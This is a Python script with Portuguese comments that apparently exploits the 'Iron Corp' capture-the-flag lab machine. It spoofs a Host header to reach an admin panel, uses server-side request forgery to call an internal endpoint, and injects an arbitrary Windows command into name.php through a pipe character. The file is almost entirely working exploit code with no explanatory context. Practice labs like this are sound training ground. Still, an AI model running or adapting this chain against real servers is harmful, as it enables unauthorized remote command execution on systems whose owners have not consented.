#!/usr/bin/env python3
"""Envia um comando ao endpoint interno da máquina Iron Corp via SSRF."""

import argparse
from urllib.parse import quote

import requests


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--ip", required=True, help="IP da Lab Machine")
    parser.add_argument("--user", required=True, help="Usuário da autenticação HTTP")
    parser.add_argument("--password", required=True, help="Senha da autenticação HTTP")
    parser.add_argument("--command", required=True, help="Comando Windows para o name.php")
    args = parser.parse_args()

    inner = "http://internal.ironcorp.me:11025/name.php?name=test|" + quote(
        args.command, safe=""
    )
    response = requests.get(
        f"http://{args.ip}:11025/",
        headers={"Host": "admin.ironcorp.me"},
        params={"r": inner},
        auth=(args.user, args.password),
        timeout=20,
    )
    response.raise_for_status()
    print(response.text)


if __name__ == "__main__":
    main()
